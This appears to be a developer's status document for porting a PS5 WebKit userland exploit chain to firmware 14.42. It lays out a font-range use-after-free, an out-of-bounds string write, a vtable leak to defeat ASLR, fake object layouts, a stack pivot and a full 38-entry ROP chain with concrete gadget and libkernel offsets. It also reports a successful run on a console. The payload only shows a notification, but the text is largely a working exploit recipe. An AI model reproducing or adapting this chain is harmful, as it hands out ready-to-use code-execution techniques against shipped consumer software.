# Probe v14: 14.42 port of the galberik-userland-2.0 userland chain

Status: probe v14 ran on the console as run 44 (2026-12-24):
`VERDICT MEASURE_OK pid=613 nret=0`. The full chain returned cleanly; the
log is in `analysis/v14-run-44.md`. This is one boot. Probe v13 (step 4 G1
test, setcontext scan) was committed but not run. The 14.42 offset values
stay `calibrated:false` until more boots agree.

## 1. Goal and source

Port the full userland chain from
<https://github.com/Andrew-dll/galberik-userland-2.0> (MIT, by Andriushka.exe
/ Andrew-dll) into a new probe version so one console boot can run:

1. `fontRanges` UAF leak of the reclaimed 0x350 chunk (828-char string).
2. Write16 to the string data, then to the StringImpl header: OOB string.
3. `CSSFontAccessor` vtable leak from the OOB base, WebKit base derive.
4. GC + 64-string final spray; final round appends a second range.
5. Fake `Font` / `GlyphPage` / `CSSFontAccessor` / FontRanges table and
   cairo cache-hit state route the call to `wk_pivot` (`mov rsp, rdi; ret`).
6. 38-qword ROP: read `wk_errno_got`, add `lk_getpid - lk_errno`, call
   `getpid`, store PID at `U+0x134`; add `lk_notify - lk_errno`, call
   `sceKernelSendNotificationRequest(0, req, 0xc30, 0)`, store return at
   `U+0x13c`; clean return through `wk_leave_ret`.
7. JS reads the PID and notify return from the final spray strings.

The ported files are `src/measure/galberik-prims-v1.js`,
`galberik-rop-v1.js` and `galberik-test-v1.js`. `src/main.js` loads only
those three (plus `core.js`, the two 14.42 placeholder tables); fontseg,
got-scan, setctx and k1 are not loaded in v14. The v13 files stay in the
tree.

The chain logic is kept verbatim in function; all new globals use `gb_*`
prefixes to avoid clashes with `core.js`. Additions: beacons and sync
marks, error capture around each trigger, leak/write/final diagnostics, ROP
qword beacons, PID + notify return read-back, and a `VERDICT` line.

## 2. 14.42 offsets and evidence

`galberik-userland-2.0` uses its `OFFSETS_14_40` set for 14.42 (its
`PROFILES['14.42']`). The table in `galberik-prims-v1.js` copies it. Two
anchors were cross-checked against our own 14.42 runs:

| Value | RVA | Evidence from probe runs |
|---|---|---|
| `vtable_css_font_accessor` | `0x3198de8` | Run 43 VT `0x816cd0de8`; `0x816cd0de8 - 0x3198de8 = 0x813b38000` (page aligned); low 12 bits `0xde8` match. |
| `wk_errno_got` | `0x336a3c0` | `VT + 0x1d15d8` = `GOT + 0x15d8` (GOT base delta `0x1d0000`). Run 5 dump: `GOT+0x15d8 = 0x827bfb890`. |
| `lk_errno` | `0xf890` | `0x827bfb890 - 0xf890 = 0x827bec000` (page aligned). |
| `lk_getpid` | `0x1ba50` | Run 5 dump: `GOT+0x15e0 = 0x827c07a50 = 0x827bec000 + 0x1ba50`. |
| `lk_notify` | `0x49a0` | Not in the run 5 dump as an exact slot; same 14.40/14.42 libkernel_web set. ROP uses `lk_notify - lk_errno = -0xaef0`. |
| (check) `mprotect` | `0x1cb80` | Run 5 dump: `GOT+0x2058 = 0x827c08b80 = 0x827bec000 + 0x1cb80`; confirms the `libkernel_web` base. |
| `vtable_trivial_font_accessor` | `0x3198e28` | `vtable_css_font_accessor + 0x40`; galberik profile. |

The other WebKit `.text` gadget RVAs in the same profile (`wk_ret`,
`wk_pop_*`, `wk_pivot 0x2acc47e`, `wk_leave_ret 0xeeec`, etc.) come from
the galberik repo. Its README says 14.42 was validated on device (author's
claim; one commit, created 2026-12-23). Run 44 executed these gadgets
through our probe: the ROP returned and stored `pid=613`, `nret=0`.

### elnino 14.40/14.42 cross-check (2026-12-24)

`BreadJS/elnino` commit `aa34343` adds `14.42` to its supported firmware
list. Its 14.42 files come from commit `fbbbc814` ("Maybe 14.42 also
works?"): `offsets/14.42.js` is `calibrated:false` and holds old
14.20/14.23 values (`wk_function_ap 0x7162570`, `wk_ret 0x4021750`,
`wk_pivot 0x6ad821e`, ...) plus four earlier 14.40 draft entries
(`wk_client_ap 0x726dbd0`, `wk_fake_client_vtable 0x726d948`,
`wk_client_font_property_changed 0x4009c20`, `wk_function_slot2
0x47f7d70`). They do not match our measured 14.42 deltas (`0x726dbd0 -
0x3198de8 = +0x40d4de8`, not `+0xccde8`), so the probe does not use them.

Elnino's merged 14.40 table (PR #39, `d53b08f`, "measured on retail
14.40") agrees with our 14.42 measurements when the anchor is
`vtable_css_font_accessor 0x3198de8`:

| elnino 14.40 (measured) | RVA | delta from VT | our 14.42 (runs 14-43) |
|---|---|---|---|
| `wk_client_ap` | `0x3265bd0` | `+0xccde8` | `clientAP +0xccde8` |
| `wk_fake_client_vtable` | `0x3265948` | `+0xccb60` | fake client vtable `+0xccb60` |
| `wk_function_ap` | `0x315a570` | `-0x3e878` | callable table `-0x3e878` |
| `wk_function_slot2` | `0x7efd70` | `-0x29a9078` | slot 2 `-0x29a9078` |

Its shared gadget RVAs also match galberik's set (11 entries): `wk_pivot
0x2acc47e`, `wk_ret 0x2bc4`, `wk_pop_rax_ret 0x2bc3`, `wk_pop_rdi_ret
0x26d19`, `wk_pop_rsi_ret 0xdaa`, `wk_pop_rdx_ret 0x90362`,
`wk_pop_rcx_ret 0x49797`, `wk_store_rax_ret 0x413da`, `wk_errno_got
0x336a3c0`, `lk_errno 0xf890`, `lk_notify 0x49a0`. This is a second source
for the 14.40 base, not a 14.42 run (elnino has none). Entries that only
galberik lists stay single-source: `lk_getpid 0x1ba50` (checked in run 5:
`GOT+0x15e0 = lkb+0x1ba50`), `wk_load_rax_rdi_ret 0x5cc66`,
`wk_pop_r14_ret 0xda9`, `wk_leave_ret 0xeeec`, `wk_ret_true 0x4e9e0`,
`add_rax_rcx_ret 0x56884`, `push_rax_ret 0x38e43`, `jmp_rcx 0x376b0`,
`vtable_trivial_font_accessor 0x3198e28`.

Why this matters: probe v13's `MEASURE-SC-PRED` anchored `getpid` at the
31-entry cluster first value, but that cluster is not `libkernel_web` (its
low-12 set does not match). `wk_errno_got` above gives the true
`libkernel_web` base for 14.42; the v13 scan prediction is superseded.

Negative check: `.text` is execute-only for reads in our probe (runs 3/4),
but execute permission is enough for the ROP to run these WebKit gadgets.

Not calibrated: `src/firmware/offsets/14.42.js` stays `calibrated:false`.
The port uses its own `GB_OFFSETS_14_42` copy and does not change the
placeholder table.

## 3. Chain layout (final chunk)

All addresses relative to `U = chunk + 0x14` (dataDelta 20); the final
828-char string occupies `U..U+0x33b`.

| Offset | Content |
|---|---|
| `0x004` | ROP qword 0 (`wk_pop_rax_ret`), 38 qwords = 304 bytes through `0x133` |
| `0x134` (`r1`) | getpid return value written by `wk_store_rax_ret` |
| `0x13c` (`r2`) | notify return value written by `wk_store_rax_ret` |
| `0x14c` (`ranges`) | fake range `{from=0, to=0x7fffffff, buffer=U+0x278}` |
| `0x164` (`backend`) | fake cairo backend object; `+0x10` (`0x174`) = `wk_pivot` |
| `0x17c` (`font`) | fake Font; `+0x50` = `U+0x004`; `+0x78` = `U+0x31c` |
| `0x1ac` (`hashTable`) | cache entry = `wk_ret_true`, slot at `0x1c4` = `U+0x1d4` |
| `0x1d4` | `glyphValue` 2 |
| `0x230` (`glyphPage`) | fake GlyphPage (value 2, back pointer `U+0x17c`) |
| `0x278` (`accessor`) | fake CSSFontAccessor vtable `vtable_trivial_font_accessor` |
| `0x2a4` (`inlineRequestOffset`) | notification request: magic `0xffffffff` at `+0x10`, tag `1` at `+0x2c`, text `POC, Hi my PS5!` at `+0x2d` |
| `0x31c` (`table`) | fake glyph lookup table |

Final table (`finalTableBytes`): 8 buckets `{buffer=U+0x14c, cap=2, size=1}`.
The final trigger appends a second range, so the hit test is
`size==2 && cap==2 && buffer==U+0x14c` in the 64-string spray.

## 4. ROP qwords (38)

`M = WebKit base`, all numbers are `BigInt.asUintN(64, ...)`:

| # | Value | # | Value |
|---|---|---|---|
| 0 | `M+0x2bc3` pop rax | 19 | `M+0x26d19` pop rdi |
| 1 | `0` | 20 | `0` |
| 2 | `M+0x2bc4` ret | 21 | `M+0xdaa` pop rsi |
| 3 | `M+0x26d19` pop rdi | 22 | `req = U+0x2a4` |
| 4 | `M+0x336a3c0` errno GOT | 23 | `M+0x90362` pop rdx |
| 5 | `M+0x5cc66` load rax,[rdi] | 24 | `0xc30` |
| 6 | `M+0x49797` pop rcx | 25 | `M+0x49797` pop rcx |
| 7 | `0x1ba50 - 0xf890 = 0xc1c0` | 26 | `0` |
| 8 | `M+0x56884` add rax,rcx | 27 | `M+0x38e43` push rax; ret |
| 9 | `M+0x38e43` push rax; ret | 28 | `M+0x26d19` pop rdi |
| 10 | `M+0x26d19` pop rdi | 29 | `U+0x13c` (r2) |
| 11 | `U+0x134` (r1) | 30 | `M+0x413da` store [rdi],rax |
| 12 | `M+0x413da` store [rdi],rax | 31 | `M+0xda9` pop r14 |
| 13 | `M+0x26d19` pop rdi | 32 | `U+0x004` |
| 14 | `M+0x336a3c0` errno GOT | 33 | `M+0x49797` pop rcx |
| 15 | `M+0x5cc66` load rax,[rdi] | 34 | `M+0xeeec` leave; ret |
| 16 | `M+0x49797` pop rcx | 35 | `M+0x2bc3` pop rax |
| 17 | `0x49a0 - 0xf890 = -0xaef0` | 36 | `100` |
| 18 | `M+0x56884` add rax,rcx | 37 | `M+0x376b0` jmp rcx |

(`push rax; ret` is an indirect call to the resolved function; the next
qword is its return address.) The console log prints the built qwords as
`MEASURE-GB-ROP-Q-0..3`; compare them to this table plus the leaked base.

## 5. Stages, beacons and sync marks

| Stage | Trigger | Sync mark | Result beacons |
|---|---|---|---|
| environment | none | none | `MEASURE-GB-ENV` |
| trigger check | `measure(trigger_family, 10)` | `GB-SYNC-TRIGGER` | `MEASURE-GB-TRIGGER` (`getterCalls`), abort `GB_TRIGGER` |
| leak round | `measure(leak_family, 10)` | `GB-SYNC-LEAK` | `MEASURE-GB-LEAK` (`ok`, `hitIdx`, `chunk`), on miss `MEASURE-GB-LEAK-DIAG`, abort `GB_LEAK_FAIL` |
| OOB write 1 | `measure(write_family, 10)` target `chunk+20`, range 2..0x10ffff | `GB-SYNC-WRITE` | `MEASURE-GB-WRITE label=oob1` |
| OOB base read | JS reads `str[8..15]` | none | `MEASURE-GB-OOB-START`, `MEASURE-GB-OOB-PTR` (`ptr`, `len`) |
| OOB write 2 | target `chunk`, range 2..0x10ffff | `GB-SYNC-WRITE` | `MEASURE-GB-WRITE label=oob2`, `MEASURE-GB-OOB-READY` |
| base leak | `oobU64(0)` | none | `MEASURE-GB-BASE` (`oob0`, `lowOk`, `base`, `alignOk`); abort `GB_VTABLE_SHAPE`/`GB_BASE_ALIGN` |
| ROP build | none | none | `MEASURE-GB-ROP`, `MEASURE-GB-ROP-Q-0..3` |
| GC + spray | none | none | `MEASURE-GB-FINAL-SPRAY` (`count=64`, `chars=828`) |
| final round | `measure(final_family, 10, '0')` | `GB-SYNC-FINAL` | `MEASURE-GB-FINAL-ROUND` (`ok`, `hit`, `target`), on miss `MEASURE-GB-FINAL-DIAG` |
| ROP return | inside the trigger | none | `MEASURE-GB-RESULT` (`returned=1`, `finalHit`, `pid`, `pidHex`, `nret`, `hitIdx`, `triggerErr`) |
| end | none | none | `MEASURE-GB-DONE`, `VERDICT MEASURE_OK pid=<pid> nret=<n>` or `MEASURE_FAIL <reason>` |

All triggers run from one JS stack (the getter fires synchronously inside
`measureText`). The sync marks use synchronous XHR (`/beacon/<tag>` POST),
so the host log keeps the last mark if the next native call kills the
WebProcess. `sendBeacon` tags carry a query with `rid`, `seq`, `ts`.

## 6. Reading the next log

| Host log | Meaning | Next step |
|---|---|---|
| `VERDICT MEASURE_OK pid=<n> nret=0` | Chain returned to JS, getpid stored, notify accepted; PS5 shows `POC, Hi my PS5!` | Userland chain works on 14.42 through our probe. |
| `MEASURE-GB-RESULT returned=1 ... pid=none` | Final trigger returned but the ROP stored no PID | Check `finalHit`, `nret`, `triggerErr`; compare ROP-Q lines with section 4. |
| `GB-SYNC-FINAL` but no `MEASURE-GB-FINAL-ROUND` | WebProcess died in the final trigger / pivot / ROP | Widen tests: call `wk_pivot` through the v13 K1 wrapper first; check ROP addresses. |
| `MEASURE-GB-ABORT GB_TRIGGER...` | `.then` getter did not run | Trigger mechanism differs; no UAF this boot. |
| `MEASURE-GB-LEAK ok=0` | Leak reclaim missed | `MEASURE-GB-LEAK-DIAG` gives bucket states; tune `GB_TUNING.keysInGetter/spray`. |
| `MEASURE-GB-WRITE ... ok=0` | Write round missed | Check `target`, `from`, `to`, diag; compare with leak chunk. |
| `MEASURE-GB-OOB-PTR ptr=0` / `GB_OOB_BASE` | Range write did not land or pointer field is zero | Check `MEASURE-GB-WRITE` targets and string len. |
| `MEASURE-GB-BASE lowOk=0` | First OOB qword is not the CSSFontAccessor vtable | Log gives the actual value; anchor may differ. |
| `MEASURE-GB-FINAL-ROUND ok=0` | Final table size field did not reach 2 | Diag lists buckets; the final append did not happen. |

If the ROP runs but `nret != 0`, the chain and getpid store still worked;
the log keeps the value (for example a request/size error). The verdict
only needs a returned trigger and a nonzero PID.

## 7. Offline checks done (no console)

- `node --check` on all three new files and `main.js`: pass.
- Node mock `repo/_scratch/mock_gb_v14.js` (not committed): simulates the
  fontRanges re-entrancy, the 0x350 reclaim, the 16-byte range write, the
  StringImpl header rewrite (data pointer -> fake object), and the ROP
  stores. Runs unchanged port code for bucket index 0, 1, 3, 7, plus
  `noTrigger` and `badLeak` failure paths: `MOCK OK`. It checks the full
  38-qword chain against an independent expected list, the fake
  Font/cairo fields, request magic/tag/text, and the beacons/verdict.
- Console run 44 (2026-12-24): passed. `VERDICT MEASURE_OK pid=613
  nret=0`, `finalHit=1`, `hitIdx=7`, all 38 ROP qwords match the formula;
  full log and notes in `analysis/v14-run-44.md`.
- Static comparison of every constant and stage against the galberik repo
  files `profiles.js`, `notify.js`, `rop.js`, `heap.js`, `fake.js`,
  `calibrate.js`, `exploit.js`.

The mock cannot prove the PS5 WebKit behavior (CFI, JIT/string flattening,
GC timing, `.text` gadget execution, notification syscall). Those remain
for the console run.

## 8. Limits

- Userland only, in the sandboxed WebContent process: no kernel read/write,
  no root, no ELF loader. The notification is the end of this chain.
- The notification request is `0xc30` bytes from `U+0x2a4`; only the first
  part (magic/tag/text) is inside the 828-char chunk; the rest is adjacent
  heap, as in the upstream chain.
- Ported from an author-validated project (14.42 "validated on device" in
  its README). Our own console run 44 passed (one boot); a second boot
  should confirm it across ASLR and heap layouts.
- `.text` gadget RVAs are not measurable from the probe (execute-only
  reads); they come from the galberik profile only.
